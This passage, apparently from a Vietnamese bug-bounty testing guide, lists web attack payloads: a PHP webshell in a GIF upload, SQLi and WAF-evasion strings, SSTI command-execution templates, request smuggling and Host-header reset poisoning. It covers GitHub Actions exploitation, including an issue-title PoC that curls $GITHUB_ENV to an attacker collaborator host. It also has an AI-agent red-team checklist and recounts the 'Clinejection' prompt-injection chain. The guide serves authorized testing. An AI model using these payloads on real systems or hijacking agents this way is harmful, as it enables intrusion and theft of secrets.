| Tham số lặp | `?next=target.com&next=evil.com` | Hai tầng chọn giá trị khác nhau |
| Path confusion | `/redirect/..%2F..%2Fevil.com` | Chuẩn hóa đường dẫn |
| Tên thật nằm trong path | `https://evil.com/target.com` | Host vẫn evil.com; nguồn gọi Unicode normalization nhưng ví dụ này chỉ thể hiện nhầm lẫn bằng mắt |

## Tải tệp

| Hướng thử | Ví dụ |
|---|---|
| Hai phần mở rộng/null byte | `file.php.jpg`, `file.php%00.jpg` |
| Hoa/thường | `file.pHp`, `file.PHP5` |
| Phần mở rộng khác | `.phtml`, `.phar`, `.shtml`, `.inc` |
| Content-Type không trùng nội dung | Header image/jpeg nhưng nội dung PHP |
| Byte nhận diện định dạng tệp | `GIF89a; <?php system($_GET['c']); ?>` |
| .htaccess | `AddType application/x-httpd-php .jpg` |
| SVG | `<svg onload=alert(1)>` |
| Race | Xử lý tệp trước khi bước dọn/kiểm tra hoàn tất |
| Polyglot | Cùng dữ liệu được hiểu là JPEG và PHP |
| Zip slip | `../../etc/cron.d/shell` trong tên mục của archive |

| Loại tệp | Byte đầu hex |
|---|---|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX/XLSX | `50 4B 03 04` |

## Race condition

Kiểm tra dùng coupon/gift card, chuyển/rút tiền, giới hạn vote/rating và xác minh OTP khi nhiều thao tác đồng thời. Đo trạng thái cuối để biết có vượt quy tắc nghiệp vụ không.

```bash
seq 20 | xargs -P 20 -I {} curl -s -X POST https://TARGET/redeem \
  -H "Authorization: Bearer $TOKEN" -d 'code=PROMO10' &
wait
```

### Turbo Intruder và single-packet attack

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=1,
                           pipeline=False,
                           engine=Engine.BURP2)
    for i in range(20):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')  # Cả 20 request được nhả theo single-packet trong mô hình công cụ hỗ trợ.

def handleResponse(req, interesting):
    table.add(req)
```

## Logic nghiệp vụ

- [ ] Số lượng âm trong giỏ hàng; giá do client gửi.
- [ ] Bỏ qua bước, ví dụ thực hiện hành động thanh toán khi chưa hoàn thành checkout.
- [ ] Trường đăng ký cho tự chọn role.
- [ ] Quyền gói cao vẫn còn sau khi hạ gói/thu hồi quyền.

## XSS

### Sink cần theo dõi trong mã

```javascript
// Mức rủi ro cao trong ngữ cảnh mẫu.
innerHTML = userInput
outerHTML = userInput
document.write(userInput)
eval(userInput)
setTimeout(userInput, ...)    // Dạng đối số là chuỗi.
setInterval(userInput, ...)
new Function(userInput)

// Mức rủi ro trung bình, còn tùy luồng dữ liệu.
element.src = userInput        // Cần xem có cho URI javascript: thực thi không.
element.href = userInput
location.href = userInput
```

### Tác động cần kiểm chứng thêm

XSS ở trang ngân hàng/admin; lấy CSRF token để gọi hành động; service worker làm nội dung tồn tại qua trang; form đăng nhập giả lấy thông tin; câu trả lời chatbot trở thành stored XSS. Mỗi hướng cần điều kiện thực tế riêng, không tự gán High/Critical từ tên chuỗi.

## SQL injection

### Mẫu phát hiện

```bash
# Thử dấu nháy đơn.
' OR '1'='1
' OR 1=1--
' UNION SELECT NULL--

# Nhận diện qua dấu lỗi.
'; SELECT 1/0--    # divide by zero error reveals SQLi
```

### Biến thể kiểm tra WAF

```sql
-- Biến thể cú pháp comment SQL.
/*!50000 SELECT*/ * FROM users
SE/**/LECT * FROM users
-- Biến thể chữ hoa/thường.
SeLeCt * FrOm uSeRs
-- Mã hóa URL.
%27 OR %271%27=%271
-- Dấu nháy Unicode.
' OR '1'='1
```

### Chọn phép thử theo DBMS

| Công nghệ gợi ý | DBMS có thể dùng | Probe thời gian nguồn nêu |
|---|---|---|
| .asp/.aspx, IIS, ASP.NET | MSSQL | `WAITFOR DELAY '0:0:5'--` |
| .php, LAMP | MySQL/MariaDB | `SLEEP(5)--` |
| Java/Spring/.jsp | PostgreSQL/MSSQL/Oracle | `pg_sleep(5)` / `WAITFOR` / `dbms_pipe.receive_message('a',5)` |
| Python/Django/Flask, Rails | PostgreSQL/MySQL | `pg_sleep(5)` / `SLEEP(5)` |

Các mẫu nhận diện: `@@version` cho MSSQL/MySQL, `version()` cho PostgreSQL, `SELECT banner FROM v$version` cho Oracle. Công nghệ web chỉ là gợi ý DB, không phải xác nhận; payload sai DB có thể thất bại dù nơi đó vẫn cần điều tra.

### Đừng chỉ thử ô tìm kiếm

- Tham số recon/`param-discover`, trường JSON, cột `ORDER BY`/`sort=`, `LIMIT`/`offset`. Tên cột cần allowlist/ánh xạ phù hợp thay vì coi bind giá trị là đã bảo vệ mọi phần truy vấn.
- Header/cookie dùng trong truy vấn: X-Forwarded-For, User-Agent, token phiên.
- Second-order: giá trị được lưu từ request trước rồi mới đi vào truy vấn sau, như hồ sơ/tên tệp.
- Kiểm tra bộ lọc REST/GraphQL, chức năng xuất dữ liệu/tạo báo cáo và tự hoàn thành/tìm kiếm.

### Xác nhận và chứng minh đọc dữ liệu

```sql
-- 1. Xác nhận dấu hiệu thật, không dừng ở một phản hồi lỗi.
' AND 1=1--  vs  ' AND 1=2--    → responses differ = boolean oracle = real
-- 2. Xác định số cột rồi cột có thể hiển thị trong mẫu SQLi.
' ORDER BY 1--  ↑ N until error → N-1 cols
0' UNION SELECT NULL,'MARKER',NULL--   → find where MARKER renders
-- 3. Chứng minh đọc dữ liệu bằng lượng tối thiểu, một giá trị phù hợp có thể đã đủ.
0' UNION SELECT NULL,@@version,NULL--               -- MSSQL/MySQL
0' UNION SELECT NULL,version(),NULL--               -- PostgreSQL
-- Mẫu gom kết quả trong một request; không thu dữ liệu nhiều hơn cần thiết cho PoC.
-- Các hàm gom chuỗi: MySQL GROUP_CONCAT, MSSQL/PG STRING_AGG, Oracle LISTAGG.
```

Đọc trái phép một dòng nhạy cảm trong bảng cấu hình/credential đã là tác động có thể báo cáo; không cần RCE. Chỉ nâng DB→OS nếu tài khoản là sysadmin/superuser **và** chương trình cho phép kiểm thử host. Nguồn nhắc `xp_cmdshell`, `COPY…FROM PROGRAM`, `INTO OUTFILE` như hướng có điều kiện, thường ngoài scope bug bounty; dừng ở bằng chứng dữ liệu phù hợp.

## GraphQL

### Introspection: lập bề mặt, chưa tự là lỗi quyền

```graphql
{ __schema { types { name fields { name type { name } } } } }
```

### Quyền theo field

```graphql
# Query thông thường chỉ trả dữ liệu chính mình.
{ user(id: 1) { name email } }
# Đối chiếu xem node() có bỏ kiểm quyền trên từng đối tượng không.
{ node(id: "dXNlcjoy") { ... on User { email phoneNumber ssn } } }
```

### Batch và rate limit

```json
[
  {"query": "{ login(email: \"user@test.com\", password: \"pass1\") }"},
  {"query": "{ login(email: \"user@test.com\", password: \"pass2\") }"},
  "...100 more..."
]
```

## LLM và tính năng AI

- [ ] Chỉ dẫn độc hại trực tiếp từ user hoặc gián tiếp qua tài liệu/URL.
- [ ] IDOR ở lịch sử hội thoại/conversation ID.
- [ ] Lộ system prompt qua roleplay/mã hóa, kèm đánh giá dữ liệu thực sự nhạy cảm.
- [ ] Lạm dụng công cụ thực thi mã.
- [ ] ASCII smuggling/ký tự Unicode không hiện rõ trong đầu ra.

### Mười nhóm AI agent theo bảng ASI của repo

Bảng dưới phản ánh quy ước được repo dùng; tài liệu gốc chọn `skills/llm-redteam/SKILL.md` làm nơi đối chiếu thống nhất.

| ID | Nhóm | Cần kiểm tra |
|---|---|---|
| ASI01 | Prompt injection/đổi mục tiêu | Đầu vào trực tiếp/gián tiếp làm agent bỏ mục tiêu được giao |
| ASI02 | Lạm dụng công cụ | Tham số fetch URL dẫn tới SSRF, code tool dẫn tới thực thi ngoài quyền |
| ASI03 | Lạm dụng đặc quyền | Agent dùng token/quyền rộng hơn người yêu cầu |
| ASI04 | Chuỗi cung ứng | Plugin/MCP/tool output không tin cậy tác động agent tiếp theo |
| ASI05 | Thực thi mã | Interpreter không an toàn hoặc thoát sandbox |
| ASI06 | Đầu độc bộ nhớ/ngữ cảnh | RAG/memory bị sửa và ảnh hưởng phiên/người dùng khác |
| ASI07 | Giao tiếp giữa agent | Giả danh/IDOR, agent A đọc ngữ cảnh B |
| ASI08 | Tự hành động vượt quyền | Hành động phá hủy thiếu xác nhận, lỗi lan truyền |
| ASI09 | Xử lý đầu ra không an toàn | Nội dung AI trở thành XSS/SQLi/command injection ở bước sau |
| ASI10 | Lộ thông tin | Prompt/khóa/cấu hình/dữ liệu người dùng nhạy cảm |

Quy tắc sàng lọc của nguồn yêu cầu chứng minh tác động như IDOR, exfiltration, RCE, ATO; chỉ gắn nhãn ASI chưa đủ kết luận được trả thưởng.

## Cache poisoning và cache deception

- [ ] Header không nằm trong khóa cache nhưng ảnh hưởng phản hồi: `X-Forwarded-Host`, `X-Original-URL`, `X-Rewrite-URL`.
- [ ] Che giấu tham số (parameter cloaking): `?param=value;poison=xss`.
- [ ] Fat GET: body của request GET được origin dùng nhưng cache không tính.
- [ ] Đường `/account/settings.css` làm cache lưu nội dung riêng như tệp tĩnh.
- [ ] Dùng Param Miner để tìm đầu vào chưa được đưa vào khóa cache.

## Làm lệch cách phân tích yêu cầu HTTP (request smuggling)

Kiểm tra CL.TE, TE.CL, H2.CL và biến thể TE như `Transfer-Encoding: xchunked`, tiền tố tab/dấu cách. Có thể dùng HTTP Request Smuggler trong Burp; kết quả vẫn cần xác minh.

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

Ví dụ minh họa frontend dùng Content-Length còn backend kết thúc ở chunk 0, để phần `SMUGGLED` lại trong bộ đệm. Cần kiểm tra byte/độ dài đúng trên request thực; không coi mô tả nguyên lý là PoC đã chạy.

## Android/mobile

Đối chiếu pinning với Frida/objection, activity/receiver export trong AndroidManifest.xml, deeplink, SharedPreferences/SQLite dạng rõ, WebView JavaScript bridge và API mobile cũ/khác web. Phân biệt khả năng quan sát trên thiết bị bạn kiểm soát với lỗi quyền phía server.

## CI/CD và GitHub Actions

Nguồn gợi ý [sisakulint](https://sisaku-security.github.io/lint/) để SAST: lúc viết ghi 52 quy tắc, theo dõi dữ liệu qua step/job/reusable workflow, phát hiện 31/38 GHSA (81,6%). Lệnh cài nguồn nêu: `brew install sisakulint`; quét `sisakulint scan .github/workflows/` hoặc `sisakulint scan --remote owner/repo`. Cảnh báo công cụ mới là khả năng cần đọc lại, chưa phải lỗi đã xác nhận.

### Tìm workflow

```bash
# Clone repo public thuộc phạm vi đọc rồi kiểm:
find . -name "*.yml" -path "*/.github/workflows/*" | head -50

# Grep nhanh các mẫu đáng xem:
grep -rn "pull_request_target\|workflow_run" .github/workflows/
grep -rn 'github\.event\.\(issue\|pull_request\|comment\)' .github/workflows/
grep -rn 'GITHUB_ENV\|GITHUB_OUTPUT\|GITHUB_PATH' .github/workflows/
grep -rn 'secrets\.\|secrets: inherit' .github/workflows/

# Chạy sisakulint trên các workflow:
sisakulint scan .github/workflows/
```

### Nhóm 1: Code injection và expression không an toàn, CICD-SEC-04

Nguyên nhân là đưa dữ liệu không tin cậy như issue title/body, tên nhánh hoặc commit message vào `run:` bằng expression GitHub. Nguồn dữ liệu cần theo dõi:

```
github.event.issue.title / .body
github.event.pull_request.title / .body / .head.ref
github.event.comment.body
github.event.review.body
github.event.pages.*.page_name
github.event.commits.*.message / .author.name
github.event.head_commit.message / .author.name
github.event.workflow_run.head_branch
github.head_ref
```

- **Expression injection:** văn bản của người ngoài trở thành cú pháp shell.

  ```yaml
  # Mẫu nguy hiểm: title issue có cú pháp shell đi vào run cùng quyền đọc môi trường.
  run: echo "${{ github.event.issue.title }}"

  # Mẫu sửa: truyền qua biến môi trường và quote shell đúng, không nội suy expression trực tiếp.
  env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "$TITLE"
  ```

- **Biến môi trường:** đầu vào chứa xuống dòng đi vào `$GITHUB_ENV` và thêm biến khác.

  ```yaml
  # Mẫu nguy hiểm: đầu vào có newline và phép gán VAR=VALUE tùy ý.
  run: echo "BRANCH=${{ github.head_ref }}" >> $GITHUB_ENV

  # Mẫu sửa minh họa dùng delimiter heredoc; vẫn phải bảo đảm delimiter không bị đầu vào giả mạo.
  run: |
    {
      echo "BRANCH<<EOF"
      echo "${{ github.head_ref }}"
      echo "EOF"
    } >> $GITHUB_ENV
  ```

- **PATH:** dữ liệu không tin cậy vào `$GITHUB_PATH` làm đổi binary được gọi.
- **Output:** ghi `$GITHUB_OUTPUT` không xử lý ranh giới multiline khiến job sau dùng giá trị khác.
- **Argument injection:** chuỗi người gửi trở thành option/đối số lệnh.

  ```yaml
  # Mẫu có rủi ro cần kiểm chứng.
  run: docker run ${{ github.event.pull_request.body }}

  # Mẫu sửa dùng dấu kết thúc option và biến môi trường.
  env:
    INPUT: ${{ github.event.pull_request.body }}
  run: docker run -- "$INPUT"
  ```

- **SSRF:** URL người ngoài chọn được truyền tới curl/wget trong runner.

### Nhóm 2: Mã checkout không tin cậy trong luồng có đặc quyền

`pull_request_target`/`workflow_run` có thể chạy trong ngữ cảnh repo chính. Nguy hiểm khi checkout mã PR rồi thực thi nó với secret/quyền của ngữ cảnh đó.

  ```yaml
  # Mẫu nguy hiểm: checkout mã PR không đáng tin trong bối cảnh có secret repo.
  on: pull_request_target
  jobs:
    build:
      steps:
        - uses: actions/checkout@v4
          with:
            ref: ${{ github.event.pull_request.head.sha }}  # Mã của bên gửi PR.
        - run: make build  # Chạy Makefile không đáng tin với quyền truy cập secret.

  # Hướng sửa: không chạy PR không đáng tin trong job đặc quyền; checkout/quyền đọc cần được thiết kế đúng.
  permissions: {}
  steps:
    - uses: actions/checkout@v4  # Mặc định checkout nhánh gốc trong ví dụ này.
  ```

Kiểm tra TOCTOU giữa duyệt nhãn và chọn ref; `secrets: inherit` ở reusable workflow; build/cache từ checkout không tin cậy; artifact từ workflow khác không xác minh nguồn.

  ```yaml
  # Mẫu nguy hiểm: tải artifact từ workflow không đáng tin rồi chạy.
  on: workflow_run
  steps:
    - uses: actions/download-artifact@v4
    - run: ./downloaded-binary  # Binary do bên ngoài kiểm soát.

  # Hướng sửa: xác minh hash/chữ ký cùng nguồn tin cậy trước khi thực thi artifact.
  ```

ArtiPACKED là hướng kiểm tra credential checkout bị đóng vào artifact; nguồn nhắc `persist-credentials: true`. Hành vi cụ thể tùy phiên bản action và đường upload, cần xem artifact thực tế.

  ```yaml
  # Mẫu đã bổ sung biện pháp bảo vệ trong ví dụ.
  - uses: actions/checkout@v4
    with:
      persist-credentials: false
  ```

### Nhóm 3: Phụ thuộc và chuỗi cung ứng, CICD-SEC-08

Kiểm tra action dùng tag thay vì SHA cố định, commit nằm trong mạng fork nhưng bị hiểu là upstream, tên tag/branch mơ hồ, GHSA đã biết, action bỏ bảo trì và image container dùng tag mutable thay vì digest SHA256.

  ```yaml
  # Tag tham chiếu có thể bị di chuyển, ảnh hưởng chuỗi cung ứng.
  uses: actions/checkout@v4

  # Cố định bằng commit SHA thay vì chỉ tên tag.
  uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11 # v4.1.1
  ```

### Nhóm 4: Secret và credential

Tìm dữ liệu được gửi ra ngoài, secret trong artifact, giá trị suy ra từ `fromJson()` chưa được che, kế thừa secret quá rộng và khóa ghi cứng trong YAML.

  ```yaml
  # Loại hidden file khi upload artifact theo ví dụ.
  - uses: actions/upload-artifact@v4
    with:
      include-hidden-files: false
  ```

  ```yaml
  # Che riêng secret dẫn xuất nếu hệ thống không tự nhận diện.
  run: |
    TOKEN=$(echo '${{ secrets.JSON_CREDS }}' | jq -r '.token')
    echo "::add-mask::$TOKEN"
  ```

### Nhóm 5: Trigger và quyền, CICD-SEC-01

Xem trigger đặc quyền có hạn chế ref/người gọi/phê duyệt/`permissions: {}` không; các biện pháp hiện có có bỏ sót đường nào không. Đối chiếu ai thực sự có quyền gắn nhãn “approved”; kiểm tra chính xác danh tính bot/người gọi. Chỉ thấy điều kiện nhãn/tên bot chưa chứng minh người ngoài sửa/giả được nó. Kiểm tra `permissions: write-all` khi chỉ cần `contents: read`, self-hosted runner nhận PR ngoài và OIDC token có thể cấp quyền cloud.

### Nhóm 6: Agent AI trong workflow

`allowed_non_write_users: "*"` có thể mở trigger cho người ngoài; công cụ Bash/Write/Edit cộng ngữ cảnh có secret làm tăng tác động. Theo dõi issue body/title được đưa vào prompt, gồm cả comment HTML ẩn trên UI nhưng có trong API.

### Quy trình CI/CD

Tìm workflow → quét → đọc lại cảnh báo Critical/High → xác định người ngoài có kích hoạt được không, dữ liệu nào đi tới chỗ thực thi, secret/quyền nào có thật → tạo PoC trong môi trường được phép → chứng minh kết quả. Không tạo PR/issue hay chạy workflow của bên khác chỉ để kiểm tra khi chưa được chương trình cho phép.

### Mẫu PoC expression injection trong nguồn

```bash
# Bước 1: tạo issue có dữ liệu đánh dấu để thử ranh giới ghép title.
gh issue create --repo TARGET/REPO --title '"; curl https://ATTACKER.burpcollaborator.net/$(cat $GITHUB_ENV | base64 -w0) #' --body "test"

# Bước 2: đối chiếu workflow kích hoạt từ issue và có thực thi title như shell không.
# Nguồn minh họa CVSS 9,3 Critical cho RCE có secret repo; điểm thật cần vector và tác động cụ thể.
```

### GHSA được nguồn chọn làm ví dụ

| GHSA | Action/dự án | Nhóm lỗi nguồn mô tả | Mức nguồn ghi |
|---|---|---|---|
| GHSA-gq52-6phf-x2r6 | tj-actions/branch-names | Injection từ tên nhánh | Critical |
| GHSA-4xqx-pqpj-9fqw | atlassian/gajira-create | Code injection ở trigger đặc quyền | Critical |
| GHSA-g86g-chm8-7r2p | check-spelling/check-spelling | Thông tin bí mật xuất hiện trong log build | Nghiêm trọng |
| GHSA-cxww-7g56-2vh6 | actions/download-artifact | Đầu độc artifact | High |
| GHSA-h3qr-39j9-4r5v | gradle/gradle-build-action | Cache từ checkout không tin cậy | High |
| GHSA-mrrh-fwg8-r2c3 | tj-actions/changed-files | Impostor commit trong chuỗi cung ứng | High |
| GHSA-phf6-hm3h-x8qp | broadinstitute/cromwell | Token lộ qua code injection | Critical |
| GHSA-qmg3-hpqr-gqvc | reviewdog/action-setup | Tag bị thay để kích hoạt mã theo thời điểm | High |
| GHSA-vqf5-2xx6-9wfm | github/codeql-action | Action chính thức có lỗi đã biết | High |
| GHSA-hw6r-g8gj-2987 | pytorch/pytorch | Chèn đối số trong quá trình build | Trung bình |

### Các chuỗi tác động cần đặt giả thuyết

Expression injection→secret→cloud; checkout không tin cậy→Makefile thực thi mã→deploy key→repo; artifact→binary phát hành; cache→build/deployment; impostor commit→action của các repo phía sau; OIDC token→quyền cloud→dữ liệu; runner tự quản→host/mạng nội bộ. Mỗi mũi tên cần bằng chứng riêng.

### Đọc sâu từ cảnh báo tới báo cáo

Nguồn tổng hợp từ 36 báo cáo, ghi tổng thưởng hơn $250K. Các ví dụ sau là nội dung nguồn mô tả; không thay cho xác minh hiện trạng từng dự án.

#### 1. Chèn mã hoặc đối số

**Câu hỏi:** người ngoài có kích hoạt workflow và đưa dữ liệu tới shell không?

Xem trigger issue/comment/fork PR cùng `if:` lọc actor/association. Theo dữ liệu xuyên action: ví dụ Bazel $13K trong nguồn truyền issue title qua `with:` tới composite action ở `bazelbuild/continuous-integration`, rồi action đặt giá trị vào `run:`. Phải đọc cả `action.yml` bên ngoài, không chỉ YAML gọi nó.

Tên nhánh bị hạn chế ký tự; nguồn nêu Ultralytics YOLO dùng `${IFS}` và brace expansion `{curl,-sSfL,URL}`. Issue title/body có điều kiện khác. Xem `permissions:` ở cả workflow/job, secret trong `env:` và quyền GITHUB_TOKEN thực tế. Nguồn mô tả Bazel từ issue title→shell composite→`BAZEL_IO_TOKEN` và token write-all→khả năng sửa mã nguồn, ảnh hưởng các bên dùng Bazel.

**Dấu hiệu loại giả thuyết:** `contains(...)`/`startsWith(...)` chỉ trả boolean thì không đưa nguyên văn label/title vào shell. Tuy vậy phải theo toàn bộ biểu thức, không loại chỉ từ tên hàm.

#### 2. Checkout không tin cậy, “pwn request”

**Câu hỏi:** có checkout mã do người ngoài kiểm soát rồi chạy thứ gì từ đó không?

Thực thi có thể gián tiếp: nguồn nêu Flank $7.5K dùng `gh pr checkout` rồi Gradle tự đọc `settings.gradle.kts`. Xem Makefile, postinstall trong package.json, setup.py, build.gradle.kts, .cargo/config.toml, Gemfile. `issue_comment` checkout `refs/pull/.../head` cũng cần xem như trigger đặc quyền, kể cả draft PR; nguồn dẫn Rspack bị lấy NPM token theo mẫu này.

Với self-hosted runner, xem có ephemeral không, quyền Docker và trạng thái giữ lại giữa job. Nguồn mô tả PyTorch: PR nhỏ được merge→trạng thái contributor→job runner tự quản→tiến trình tồn tại qua job/runner lồng→chờ job có quyền→PAT. Chỉ xác minh trong môi trường được phép; không cần thu secret thật để chứng minh một đường thực thi trong bản thử.

TOCTOU xảy ra khi duyệt một phiên bản nhưng checkout ref có thể đổi trước lúc chạy; **SHA cố định tại thời điểm duyệt** khác với tên nhánh/ref mutable. Chuỗi source nêu lấy PAT từ cấu hình/môi trường/bộ nhớ rồi kết hợp quyền vượt bảo vệ nhánh; phải chứng minh quyền thật, không suy từ việc có shell.

**Dấu hiệu giảm/loại tác động:** chặn PR fork, token chỉ đọc, `permissions: {}`, runner ephemeral. Mỗi biện pháp chặn một phần chuỗi, không bảo đảm mọi lỗi đều biến mất.

#### 3. Artifact poisoning

**Câu hỏi:** workflow PR ít quyền có tạo artifact mà workflow đặc quyền khác tải về và sử dụng không?

Theo luồng producer→consumer qua `workflow_run`, nguồn repo/nhánh/run ID, vị trí giải nén và chỗ thực thi sau đó. Giải nén vào `path: .` hoặc thư mục chứa binary/script có thể ghi đè mã; thư mục riêng như `${{ runner.temp }}/artifacts` giúp tách dữ liệu nhưng vẫn phải kiểm tra nội dung khi dùng. Nguồn dẫn Rust release pipeline không xác minh nguồn fork.

Kiểm tra ArtiPACKED: checkout có giữ credential và upload quá rộng gồm .git/.env không? Hành vi phụ thuộc phiên bản upload-artifact và cấu hình hidden file. Cùng một workflow nối bằng `needs:` không tự chứng minh có ranh giới tin cậy chéo; vẫn cần xem quyền của bên tạo và bên dùng.

**Dấu hiệu giảm/loại:** xác minh producer/fork, không dùng artifact ngoài làm mã, `persist-credentials: false`, không đóng credential vào artifact.

#### 4. Cache poisoning

**Câu hỏi:** người ngoài có ghi được dữ liệu cache mà một job đặc quyền thực sự khôi phục và thực thi không?

Nguồn nhấn mạnh key dự đoán được như `hashFiles('package-lock.json')`, thư mục npm/pip/Gradle, workflow_run/dispatch và job publish định kỳ. Tuy nhiên **trùng tên key chưa chứng minh dùng chung cache**: phải đối chiếu cả phạm vi branch/ref và quyền đọc/ghi của nền tảng. Các nhận định nguồn về PR/default-branch cache cần được kiểm chứng bằng đường producer/consumer thực tế.

Xem key ở mỗi workflow, `restore-keys`, ai ghi cache và job nào nhận nó; thêm SHA/run ID hoặc tách key có thể giảm chia sẻ nhưng không thay cho kiểm tra nguồn cache. Nguồn nêu TTL 7 ngày và mẫu Cacheract giữ mã qua restore→build→save, cùng “Clinejection”: prompt injection→npm install từ commit ngoài→npm cache→publish đêm→token VSCE_PAT/OVSX_PAT/NPM_RELEASE_TOKEN→bản Cline v2.3.0 độc hại trong 8 giờ. Đây là chuỗi được nguồn kể lại, không phải kết quả thử ở repo này.

**Dấu hiệu giảm/loại:** job không tin cậy chỉ restore, key/phạm vi tách biệt, không có đường tới consumer đặc quyền. Cần xác nhận cả fallback key.

#### 5. Máy tự quản lý dùng để chạy CI (self-hosted runner)

**Câu hỏi:** repo công khai có cho người ngoài kích hoạt mã trên hạ tầng tự quản không?

Xem chính sách duyệt mọi cộng tác viên ngoài hay chỉ lần đầu. Nguồn nêu runner-images $20K và một PR sửa lỗi nhỏ được merge để đổi trạng thái contributor. Runner lâu dài có thể giữ tiến trình/tệp qua job; nguồn nhắc `RUNNER_TRACKING_ID=0`, container tách rời và “Runner-on-Runner” đăng ký runner lồng với tổ chức khác. Đây là lý do phải kiểm tra cách dọn trạng thái, không phải chỉ kiểm tra kết thúc job.

Đối chiếu job đặc quyền chạy sau, quyền Docker/host và đường tiếp cận mạng. Nguồn dẫn PyTorch 3 bot PAT→93 repo→quyền ghi S3→rủi ro chuỗi phân phối. Quyền Docker có thể dẫn tới quyền host nếu cấu hình cho phép; không mặc nhiên mọi container đều có quyền đó.

**Dấu hiệu giảm/loại:** runner ephemeral, duyệt mọi người ngoài, không có quyền Docker/host, repo không nhận người ngoài. Cần xem chúng có thực sự chặn đường đang xét không.

#### 6. Chuỗi cung ứng, SHA/tag/ref

**Câu hỏi:** action dùng tag có thể thay đổi, repo/owner hoặc commit mà người tấn công điều khiển được không?

Nguồn dẫn Legit Security 2024 với 98,4% repo chưa pin SHA; sự cố tj-actions đổi nhiều tag, ảnh hưởng 23K repo, 218 trường hợp lộ secret được xác nhận. Impostor commit cần kiểm tra commit thuộc nhánh/owner nào trong mạng fork; một SHA tồn tại không tự chứng minh nguồn upstream đáng tin. RepoJacking có thể xảy ra sau đổi tên owner: nguồn nêu MirrorNG→MirageNet và unity-runner. Owner cũ trả 404 chỉ là manh mối, chưa bảo đảm tên/repo có thể đăng ký lại.

Nguồn mô tả mã lấy bộ nhớ Runner.Worker, mã hóa rồi ghi log như một kiểu che giấu exfiltration. Khi kiểm chứng, dùng dữ liệu đánh dấu trong bản fork được phép thay vì lấy secret production.

**Dấu hiệu giảm/loại:** pin SHA đầy đủ 40 ký tự đã xác minh nguồn, quản lý cập nhật bằng Dependabot, allowlist action của tổ chức. Pin SHA không tự biến một commit độc hại thành an toàn.

#### 7. Trợ lý AI trong quy trình CI

**Câu hỏi:** Gemini CLI/Claude Code/Cline/Codex hoặc agent khác có nhận prompt chịu ảnh hưởng người ngoài không?

Theo trigger→issue body/comment HTML→prompt→tool→quyền runner/secret. Công cụ Bash/Write/Edit làm tăng tác động nếu chỉ dẫn không tin cậy có thể điều khiển hành động. Chuỗi nhiều giai đoạn có thể đi qua cache/publish như ví dụ Clinejection, nhưng từng bước phải được chứng minh.

**Dấu hiệu giảm/loại:** kiểm tra `author_association` MEMBER/OWNER trước khi xử lý, chế độ read-only/no-exec thực sự có hiệu lực và token ít quyền. Tên cờ hay điều kiện xuất hiện trong YAML chưa đủ chứng minh cấu hình an toàn.

#### 8. Quyền và secret là yếu tố khuếch đại

`secrets: inherit`, thiếu `permissions:` hoặc token rộng thường làm tác động lỗi khác lớn hơn; riêng chúng chưa tự là lỗi khai thác. Đọc quyền mặc định thực tế thay vì giả định luôn write-all. Nguồn gợi ý đường `contents: write`→tạo workflow→tiếp cận secret theo mẫu CVE-2022-46258; phải đối chiếu thêm hạn chế tạo workflow, loại token và chính sách hiện hành trước khi kết luận.

Tài liệu nguồn để đọc sâu:

- [36 báo cáo của sisaku-security](https://github.com/sisaku-security/agent-idea/tree/main/bugbountyreport).
- [Bảng GHSA và phát hiện của sisakulint](https://sisaku-security.github.io/lint/docs/advisory/).
- [DEF CON 32](https://media.defcon.org/DEF%20CON%2032/), bài Grand Theft Actions của Khan/Stawinski.
- [Loạt bài GitHub Actions của Synacktiv](https://www.synacktiv.com/en/publications/github-actions-exploitation-introduction).

## SSTI

### Mẫu phép tính

```
{{7*7}}          -> 49 = Jinja2 / Twig / generic
${7*7}           -> 49 = Freemarker / Pebble / Velocity
<%= 7*7 %>       -> 49 = ERB (Ruby)
#{7*7}           -> 49 = Mako / some Ruby
*{7*7}           -> 49 = Spring (Thymeleaf)
{{7*'7'}}        -> 7777777 = Jinja2 (Twig gives 49)
```

Tìm ở tên/bio/description, template email/hóa đơn, lỗi tùy biến, PDF/report export, tham số đường dẫn và truy vấn tìm kiếm. Điều cần xác nhận là dữ liệu được đánh giá như biểu thức, không chỉ phản chiếu.

### Jinja2, Python/Flask

```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

### Twig, PHP/Symfony

```php
{{["id"]|filter("system")}}
```

### FreeMarker, Java

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

### ERB, Rails

```ruby
<%= `id` %>
```

## Subdomain takeover

### Phát hiện DNS/tài nguyên bỏ trống

```bash
# Tìm CNAME còn trỏ tới dịch vụ đã bỏ.
cat /tmp/subs.txt | dnsx -silent -cname -resp | grep -i "CNAME" | tee /tmp/cnames.txt
# Xem các hậu tố github.io, heroku.com, azurewebsites.net, netlify.app và s3.amazonaws.com.

# Nhận diện dấu takeover tự động, cần xác minh điều kiện claim.
nuclei -l /tmp/subs.txt -t ~/nuclei-templates/takeovers/ -o /tmp/takeovers.txt
```

### Dấu hiệu nhận diện dịch vụ

```
"There isn't a GitHub Pages site here"  -> GitHub Pages
"NoSuchBucket"                          -> AWS S3
"No such app"                           -> Heroku
"404 Web Site not found"                -> Azure App Service
"Fastly error: unknown domain"          -> Fastly CDN
"project not found"                     -> GitLab Pages
"It looks like you may have typed..."   -> Shopify
```

Phục vụ nội dung ở subdomain có thể là tác động ban đầu. Kiểm tra tiếp cookie Domain, OAuth redirect_uri hoặc CSP tin subdomain đó. Các hướng cookie→ATO/CSP→XSS phải chứng minh đúng điều kiện; tên subdomain hoặc dấu lỗi dịch vụ chưa đủ xác nhận chiếm được.

## Các đường chiếm tài khoản, ATO

### 1. Đầu độc liên kết reset qua Host

```bash
POST /forgot-password
Host: attacker.com
Content-Type: application/x-www-form-urlencoded
email=victim@company.com
# Reset link gửi token tới host ngoài có thể tạo ATO nếu token dùng được và luồng nạn nhân khả thi.
# Thử thêm X-Forwarded-Host, X-Host và X-Forwarded-Server theo luồng proxy.
```

### 2. Token reset lộ qua Referer

